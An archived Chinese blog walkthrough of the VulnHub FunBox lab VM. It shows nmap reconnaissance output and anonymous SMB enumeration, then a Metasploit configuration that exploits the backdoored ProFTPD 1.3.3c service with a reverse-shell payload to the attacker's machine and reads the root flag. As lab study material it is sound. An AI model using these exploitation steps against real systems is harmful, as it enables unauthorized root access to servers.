---
title: FunBox
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/11/15/funbox
published_at: '2026-11-15'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: FunBox 这个靶机来自开源社区vulhub 下载链接： https://do…
license: 版权归原作者所有
content_hash: sha256:07cf4fc608bb43b3a552e66438930f7fe49bb1036074d2fa59a2fcad06d09956
---

> **原文标题**：FunBox
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/11/15/funbox>
> **发布日期**：2026-11-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年11月15日2026年11月15日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# FunBox

这个靶机来自开源社区vulhub

下载链接：

https://download.vulnhub.com/funbox/FunBox.ova

## About

Boot2Root ! This is a reallife szenario, but easy going. You have to enumerate and understand the szenario to get the root-flag in round about 20min.

This VM is created/tested with Virtualbox. Maybe it works with vmware.

Have fun…

This works better with VirtualBox rather than VMware

作者一直推荐使用virtualBox，但是我喜欢用vmware，所以问题如下，让ai修改一下就好了

![image-20261104200832028](./images/02.webp)

## 信息收集

```bash
sudo nmap -sn 192.168.98.136/24

──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sn 192.168.98.136/24
[sudo] password for kali:
Sorry, try again.
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-04 07:12 -0500
Nmap scan report for 192.168.98.1
Host is up (0.00032s latency).
MAC Address: 00:50:56:C0:00:08 (VMware)
Nmap scan report for 192.168.98.2
Host is up (0.00018s latency).
MAC Address: 00:50:56:F3:40:B0 (VMware)
Nmap scan report for 192.168.98.140
Host is up (0.00034s latency).
MAC Address: 00:0C:29:90:53:B2 (VMware)
Nmap scan report for 192.168.98.254
Host is up (0.00018s latency).
MAC Address: 00:50:56:FE:1D:FF (VMware)
Nmap scan report for 192.168.98.136
Host is up.
Nmap done: 256 IP addresses (5 hosts up) scanned in 2.96 seco
```

对其开放的端口进行扫描：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --min-rate 10000 -p- 192.168.98.140
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-04 07:14 -0500
Nmap scan report for 192.168.98.140
Host is up (0.0013s latency).
Not shown: 65527 closed tcp ports (reset)
PORT    STATE SERVICE
21/tcp  open  ftp
22/tcp  open  ssh
25/tcp  open  smtp
80/tcp  open  http
110/tcp open  pop3
139/tcp open  netbios-ssn
143/tcp open  imap
445/tcp open  microsoft-ds
MAC Address: 00:0C:29:90:53:B2 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 19.36 seconds
```

![image-20261104201503133](./images/03.webp)

对端口进行详细信息扫描：

```bash
sudo nmap -sT -sV -sC -O -p21,22,25,80,110,139,143,445,9001 192.168.98.140
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sV -sC -O -p21,22,25,80,110,139,143,445,9001 192.168.98.140
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-04 07:16 -0500
Nmap scan report for 192.168.98.140
Host is up (0.0078s latency).

PORT     STATE  SERVICE     VERSION
21/tcp   open   ftp         ProFTPD 1.3.3c
22/tcp   open   ssh         OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 a6:0e:30:35:3b:ef:43:44:f5:1c:d7:c6:58:64:09:92 (RSA)
|   256 c2:d8:bd:62:bf:13:89:28:f8:61:e0:a6:c4:f7:a5:bf (ECDSA)
|_  256 12:60:6e:58:ee:f2:bd:9c:ff:b0:35:05:83:08:71:b8 (ED25519)
25/tcp   open   smtp        Postfix smtpd
|_smtp-commands: funbox11, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN
| ssl-cert: Subject: commonName=funbox11
| Not valid before: 2021-07-19T16:52:14
|_Not valid after:  2031-07-17T16:52:14
|_ssl-date: TLS randomness does not represent time
80/tcp   open   http        Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Funbox: Scriptkiddie
|_http-generator: WordPress 6.5.14
110/tcp  open   pop3?
139/tcp  open   netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
143/tcp  open   imap        Dovecot imapd
|_imap-capabilities: CAPABILITY
445/tcp  open   netbios-ssn Samba smbd 4.3.11-Ubuntu (workgroup: WORKGROUP)
9001/tcp closed tor-orport
MAC Address: 00:0C:29:90:53:B2 (VMware)
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.14, Linux 3.8 - 3.16
Network Distance: 1 hop
Service Info: Hosts:  funbox11, FUNBOX11; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb-os-discovery:
|   OS: Windows 6.1 (Samba 4.3.11-Ubuntu)
|   Computer name: funbox11
|   NetBIOS computer name: FUNBOX11\x00
|   Domain name: \x00
|   FQDN: funbox11
|_  System time: 2026-11-04T13:18:54+01:00
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
|_nbstat: NetBIOS name: FUNBOX11, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| smb2-time:
|   date: 2026-11-04T12:18:54
|_  start_date: N/A
|_clock-skew: mean: -19m59s, deviation: 34m37s, median: 0s

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 182.86 seconds
```

21端口一般是ftp服务：**ProFTPD 是 Linux/Unix 平台上一款开源 FTP 服务端程序，默认监听 TCP 21 端口（FTP 控制通道）**，用来提供文件上传、下载、目录浏览服务，配置风格模仿 Apache，支持虚拟主机、模块扩展、虚拟用户，和 vsftpd、pure-ftpd 是同类 FTP 软件OpenBSD

漏洞脚本扫描：

```bash
──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --script=vuln -p21,22,25,80,110,139,445 192.168.98.140
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-14 20:01 -0500
Nmap scan report for 192.168.98.140
Host is up (0.00063s latency).

PORT    STATE SERVICE
21/tcp  open  ftp
| ftp-proftpd-backdoor:
|   This installation has been backdoored.
|   Command: id
|_  Results: uid=0(root) gid=0(root) groups=0(root),65534(nogroup)
22/tcp  open  ssh
25/tcp  open  smtp
| ssl-dh-params:
|   VULNERABLE:
|   Anonymous Diffie-Hellman Key Exchange MitM Vulnerability
|     State: VULNERABLE
|       Transport Layer Security (TLS) services that use anonymous
|       Diffie-Hellman key exchange only provide protection against passive
|       eavesdropping, and are vulnerable to active man-in-the-middle attacks
|       which could completely compromise the confidentiality and integrity
|       of any data exchanged over the resulting session.
|     Check results:
|       ANONYMOUS DH GROUP 1
|             Cipher Suite: TLS_DH_anon_WITH_AES_128_GCM_SHA256
|             Modulus Type: Safe prime
|             Modulus Source: Unknown/Custom-generated
|             Modulus Length: 2048
|             Generator Length: 8
|             Public Key Length: 2048
|     References:
|_      https://www.ietf.org/rfc/rfc2246.txt
| smtp-vuln-cve2010-4344:
|_  The SMTP server is not Exim: NOT VULNERABLE
80/tcp  open  http
|_http-csrf: Couldn't find any CSRF vulnerabilities.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-slowloris-check:
|   VULNERABLE:
|   Slowloris DOS attack
|     State: LIKELY VULNERABLE
|     IDs:  CVE:CVE-2007-6750
|       Slowloris tries to keep many connections to the target web server open and hold
|       them open as long as possible.  It accomplishes this by opening connections to
|       the target web server and sending a partial request. By doing so, it starves
|       the http server's resources causing Denial Of Service.
|
|     Disclosure date: 2009-09-17
|     References:
|       http://ha.ckers.org/slowloris/
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2007-6750
| http-wordpress-users:
| Username found: admin
|_Search stopped at ID #25. Increase the upper limit if necessary with 'http-wordpress-users.limit'
| http-enum:
|   /wp-login.php: Possible admin folder
|   /readme.html: Wordpress version: 2
|   /: WordPress version: 6.5.14
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.
|   /wp-login.php: Wordpress login page.
|   /wp-admin/upgrade.php: Wordpress login page.
|_  /readme.html: Interesting, a readme.
110/tcp open  pop3
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
MAC Address: 00:0C:29:90:53:B2 (VMware)

Host script results:
|_smb-vuln-ms10-061: false
|_smb-vuln-ms10-054: false
| smb-vuln-regsvc-dos:
|   VULNERABLE:
|   Service regsvc in Microsoft Windows systems vulnerable to denial of service
|     State: VULNERABLE
|       The service regsvc in Microsoft Windows 2000 systems is vulnerable to denial of service caused by a null deference
|       pointer. This script will crash the service if it is vulnerable. This vulnerability was discovered by Ron Bowes
|       while working on smb-enum-sessions.
|_

Nmap done: 1 IP address (1 host up) scanned in 321.87 seconds
```

ftp值“

```bash
  Command: id
|_  Results: uid=0(root) gid=0(root) groups=0(root),65534(nogroup)
```

似乎告诉我们权限很高。

Username found: admin

对UDP进行扫描：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sU --top-ports 100 -Pn 192.168.98.140
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-04 07:16 -0500
Nmap scan report for 192.168.98.140
Host is up (0.00064s latency).
Not shown: 55 closed udp ports (port-unreach), 44 open|filtered udp ports (no-response)
PORT    STATE SERVICE
137/udp open  netbios-ns
MAC Address: 00:0C:29:90:53:B2 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 52.83 seconds
```

UDP没有暴露出什么有效信息面。

|_http-title: Funbox: Scriptkiddie
|_http-generator: WordPress 6.5.14

80端口大致是wrodpress这个cms

smb可以匿名登录，同时开放了smtp服务。

80端口：

![image-20261115091248272](./images/04.webp)

记得增加/etc/hosts

![image-20261115091445147](./images/05.webp)

存在admin用户

果然没错，就是wordpress

![image-20261115091401712](./images/06.webp)

去看看smb

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ smbclient -N -L 192.168.98.140

    Sharename       Type      Comment
    ---------       ----      -------
    print$          Disk      Printer Drivers
    IPC$            IPC       IPC Service (funbox11 server (Samba, Ubuntu))
Reconnecting with SMB1 for workgroup listing.

    Server               Comment
    ---------            -------

    Workgroup            Master
    ---------            -------
    WORKGROUP            FUNBOX11
```

没有有效的信息面。

去看看ftp：

21/tcp open ftp
| ftp-proftpd-backdoor:
| This installation has been backdoored.
| Command: id
|_ Results: uid=0(root) gid=0(root) groups=0(root),65534(nogroup)

```bash
PORT     STATE  SERVICE     VERSION
21/tcp   open   ftp         ProFTPD 1.3.3c
```

![image-20261115092725112](./images/07.webp)

CVE-2010-20103

```bash
# 1. 设置目标 IP
set RHOSTS 192.168.98.140

# 2. 设置你的 Kali IP (注意是 LHOST，没有 'S')
set LHOST 192.168.98.136

# 3. 设置正确的 Payload
set PAYLOAD cmd/unix/reverse

# 4. 发起攻击
run
```

![image-20261115094756687](./images/08.webp)

```bash
cat root.txt
$$$$$$$$\                  $$\
$$  _____|                 $$ |
$$ |   $$\   $$\ $$$$$$$\  $$$$$$$\   $$$$$$\  $$\   $$\ $$\
$$$$$\ $$ |  $$ |$$  __$$\ $$  __$$\ $$  __$$\ \$$\ $$  |\__|
$$  __|$$ |  $$ |$$ |  $$ |$$ |  $$ |$$ /  $$ | \$$$$  /
$$ |   $$ |  $$ |$$ |  $$ |$$ |  $$ |$$ |  $$ | $$  $$<  $$\
$$ |   \$$$$$$  |$$ |  $$ |$$$$$$$  |\$$$$$$  |$$  /\$$\ \__|
\__|    \______/ \__|  \__|\_______/  \______/ \__/  \__|

 $$$$$$\                      $$\            $$\     $$\       $$\       $$\       $$\ $$\
$$  __$$\                     \__|           $$ |    $$ |      \__|      $$ |      $$ |\__|
$$ /  \__| $$$$$$$\  $$$$$$\  $$\  $$$$$$\ $$$$$$\   $$ |  $$\ $$\  $$$$$$$ | $$$$$$$ |$$\  $$$$$$\
\$$$$$$\  $$  _____|$$  __$$\ $$ |$$  __$$\\_$$  _|  $$ | $$  |$$ |$$  __$$ |$$  __$$ |$$ |$$  __$$\
 \____$$\ $$ /      $$ |  \__|$$ |$$ /  $$ | $$ |    $$$$$$  / $$ |$$ /  $$ |$$ /  $$ |$$ |$$$$$$$$ |
$$\   $$ |$$ |      $$ |      $$ |$$ |  $$ | $$ |$$\ $$  _$$<  $$ |$$ |  $$ |$$ |  $$ |$$ |$$   ____|
\$$$$$$  |\$$$$$$$\ $$ |      $$ |$$$$$$$  | \$$$$  |$$ | \$$\ $$ |\$$$$$$$ |\$$$$$$$ |$$ |\$$$$$$$\
 \______/  \_______|\__|      \__|$$  ____/   \____/ \__|  \__|\__| \_______| \_______|\__| \_______|
                                  $$ |
                                  $$ |
                                  \__|

Please, tweet this to: @0815R2d2
Thank you...
```

## 总结

考察信息收集

[FunBox](https://grrchmy.cn/2026/11/15/funbox/)
<https://grrchmy.cn/2026/11/15/funbox/>

作者
:   清屿

发布于
:   2026年11月15日

更新于
:   2026年11月15日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
